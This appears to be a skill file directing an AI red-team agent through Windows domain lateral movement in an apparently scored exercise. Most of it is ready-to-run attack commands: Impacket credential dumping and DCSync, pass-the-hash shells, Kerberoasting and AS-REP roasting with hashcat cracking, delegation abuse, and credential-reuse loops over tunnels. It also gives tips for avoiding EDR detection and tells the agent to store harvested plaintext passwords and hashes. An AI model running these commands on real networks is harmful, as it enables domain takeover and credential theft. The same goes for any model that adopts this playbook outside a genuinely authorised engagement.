---
name: lateral-movement
description: Intranet lateral movement and privilege escalation: the Impacket suite (PtH/PsExec/WMI/DCOM/Kerberos/credential dumping) + enum4linux/smbclient information enumeration
whenToUse: Already inside the intranet; need to move laterally to other hosts with existing credentials or hashes, enumerate the domain environment, dump credentials, and find the path to the domain controller
role: internal
enabled: true
---

# Intranet lateral movement and privilege escalation (Impacket suite)

Once one machine and intranet reachability are in hand, **moving laterally to more hosts** (`server-host`) and **finding the domain controller/core systems** (`central-system`)
are the main line of the intranet phase. This machine already has **61 `impacket-*` commands** (bundled with Kali), the main toolset for this phase.

## Local tools

| Tool | Path | Purpose |
| --- | --- | --- |
| Impacket suite | `/usr/bin/impacket-*` (61 commands) | Protocol-level lateral movement, credential dumping, Kerberos attacks |
| enum4linux | `/usr/bin/enum4linux` | SMB/domain information enumeration (users, shares, policies) |
| smbclient | `/usr/bin/smbclient` | Share browsing and read/write |
| nbtscan | `/usr/bin/nbtscan` | NetBIOS name scanning |
| proxychains4 | `/usr/bin/proxychains4` | Reach the intranet through a tunnel (**use `-f` temporary configs only**) |

## 0. What to do first (information determines the play)

```bash
# 1) See what I have (credentials/hashes/domain info)
#    redteam_credential_list / redteam_access_list / redteam_asset_query
# 2) Enumerate the domain environment (once a domain account exists)
impacket-GetADUsers <domain>/<user>:<pass> -dc-ip <DC_IP> -all
impacket-GetADComputers <domain>/<user>:<pass> -dc-ip <DC_IP>
enum4linux -a <target>               # enumerates users/shares/policies even without credentials

# 3) Shares and files
smbclient -L //<target> -N                                  # list shares over a null session
smbclient //<target>/<share> -U <user>%<pass>                # read a share
impacket-smbclient <domain>/<user>:<pass>@<target>           # interactive; supports cd/ls/get/put
```

**Intranet scanning still uses gogo/fscan** (skills `gogo-intranet` / `fscan-intranet`) — this skill covers "how to move once you are in".

## 1. Credential dumping (top priority after taking a machine)

```bash
# 1) Remotely dump SAM/LSA/SECRETS (needs admin credentials)
impacket-secretsdump <domain>/<user>:<pass>@<target>
impacket-secretsdump -hashes :<NThash> <domain>/<user>@<target>    # dump directly with a hash

# 2) Dump only the local SAM
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# 3) DCSync (with domain-admin/replication rights, grab every hash in the domain) — the key step straight to the DC
impacket-secretsdump <domain>/<admin>:<pass>@<DC_IP> -just-dc

# 4) Capture plaintext/tickets: with a target-side tool (such as mimikatz) or lsassy
#    Once hashes are obtained, crack them offline with credential-attack, or PtH directly (see below)
```

**Output handling**: `redteam_credential_add` each dumped `NTLM` hash (`source=凭据转储` = credential dumping;
write plaintext passwords into `secret_value`; write hashes into `note` or `secret_value` with the type noted), and store the files in `runs/`.

## 2. Pass-the-Hash (PtH; move laterally without cracking)

```bash
# Command execution
impacket-psexec  -hashes :<NThash> <domain>/<user>@<target>          # interactive SYSTEM shell (noisy)
impacket-wmiexec -hashes :<NThash> <domain>/<user>@<target>          # semi-interactive, less noise (recommended)
impacket-atexec  -hashes :<NThash> <domain>/<user>@<target> "whoami" # single command, quietest
impacket-smbexec -hashes :<NThash> <domain>/<user>@<target>          # execute via a service

# Pull files
impacket-smbclient -hashes :<NThash> <domain>/<user>@<target>

# Databases
impacket-mssqlclient -hashes :<NThash> <domain>/<user>@<target>
```

**psexec drops a service, is noisy, and may be blocked by AV**; prefer `wmiexec`/`atexec`.

## 3. Kerberos attacks (with a domain environment)

```bash
# 1) Username enumeration + AS-REP capture (no password needed; find accounts without pre-auth)
impacket-GetNPUsers <domain>/ -usersfile runs/users.txt -dc-ip <DC_IP> -format hashcat -outputfile runs/asrep.txt
hashcat -m 18200 runs/asrep.txt /usr/share/wordlists/rockyou.txt      # offline cracking

# 2) Kerberoasting (find service accounts with an SPN, capture TGS and crack offline)
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile runs/kerberoast.txt
hashcat -m 13100 runs/kerberoast.txt /usr/share/wordlists/rockyou.txt

# 3) Requesting and using tickets
impacket-getTGT <domain>/<user>:<pass> -dc-ip <DC_IP>            # request a TGT → .ccache
export KRB5CCNAME=/path/to/user.ccache
impacket-wmiexec -k -no-pass <domain>/<user>@<target>            # move laterally with the ticket

# 4) Delegation attacks (an in-domain privilege-escalation path)
impacket-findDelegation <domain>/<user>:<pass> -dc-ip <DC_IP>
impacket-getST -spn <spn> -impersonate administrator <domain>/<user>:<pass>
```

## 4. Credential reuse (much faster than attacking; always try first)

After obtaining any account/hash, **try lateral movement first** rather than rushing to attack a new vulnerability:
1. Try the same password on other hosts (batched `wmiexec`) + other protocols (SMB/WinRM/RDP/SSH/MSSQL/MySQL);
2. Local administrator password reuse (machines imaged from the same image often share passwords) — **this is the single highest-yield move in intranet lateral movement**;
3. Domain account → try every machine in the domain, shares, OA/mail/jump servers/operations platform consoles;
4. Hash → PtH to every reachable host (write a loop, using `runs/hosts.txt`).

## 5. Working with tunnels (when intranet targets are not directly reachable)

```bash
# Add proxychains4 to every command, using a temporary config (do not modify the system config)
cat > runs/proxychains-1080.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

proxychains4 -f runs/proxychains-1080.conf impacket-wmiexec -hashes :<hash> <domain>/<user>@10.0.0.5
proxychains4 -f runs/proxychains-1080.conf enum4linux -a 10.0.0.6
# ⚠️ Note: proxychains only proxies TCP; the UDP part of Kerberos and some reverse-connection scenarios need chisel/frp port mappings
```

## 6. Discipline and boundaries

1. **Converge first**: the goal of the intranet phase is **core systems** (domain controller / jump server / operations platform / database cluster / code repository / backup system),
   not hammering every machine. Lateral movement is only a means; the scoring items are `server-host` and `central-system`.
2. **Noise control**: `psexec` drops services and `secretsdump` touches LSASS, both of which draw EDR attention;
   prefer `wmiexec`/`atexec`, control the frequency, and do not brute-force lateral movement across an entire segment.
3. **Do not lock yourself out**: consecutive domain-account failures trigger lockout policy; reuse existing credentials first, and for weak-password brute-force follow the rate-limiting discipline in skill `credential-attack`.
4. **Destructive operations are forbidden**: do not stop services, do not change system configuration, do not delete logs (unless the exercise explicitly requires it and the user agrees).
5. **Register every new host**: `redteam_asset_add` (intranet asset, `scope` automatically internal),
   on successful access `redteam_access_add`, credentials `redteam_credential_add`.

## 7. Output and persistence (mandatory)

1. **Score every host reached laterally**: `redteam_score_hit` (`server-host`), with `evidence` as
   "源主机 → 目标主机:端口｜用什么凭据/哈希｜执行结果" = "source host → target host:port | which credential/hash was used | execution result" (e.g. `10.0.0.5 → 10.0.0.9:445｜PtH 本地管理员哈希｜whoami=nt authority\system`).
2. **Score core systems**: reaching the domain controller/jump server/operations platform/database cluster → `central-system`;
   obtaining large amounts of data → `bigdata-system` (**you must write the actual record count; only ≥1 million records counts**).
3. **Persist credentials**: `redteam_credential_add`, with `source` stated clearly (`凭据转储`/`Kerberoasting`/`AS-REP`/`凭据复用`/`离线破解` = credential dumping / Kerberoasting / AS-REP / credential reuse / offline cracking),
   `tool` holding the actual command text, plaintext passwords in `secret_value`, and file paths in `secret_ref`.
4. **Persist access sessions**: `redteam_access_add` (`method=smb`/`wmi`/`pth`/`kerberos`/`ssh`/`rdp`).
5. `redteam_chain_add` for each key action: `stage_code=internal` (obtaining privileges in the intranet) or `target` (taking the target),
   **`tool` holds the actual command text** (including key parameters such as `-hashes`, `-k -no-pass`, and the `proxychains4 -f ...` prefix),
   and `result` the output summary — the report must be reproducible from it.
6. **Backfill the knowledge base**: verified effective generic exploit scripts go into `redteam_poc_add` (with `category` + `engagement` + `asset_target` + `verified_note`, sanitized).
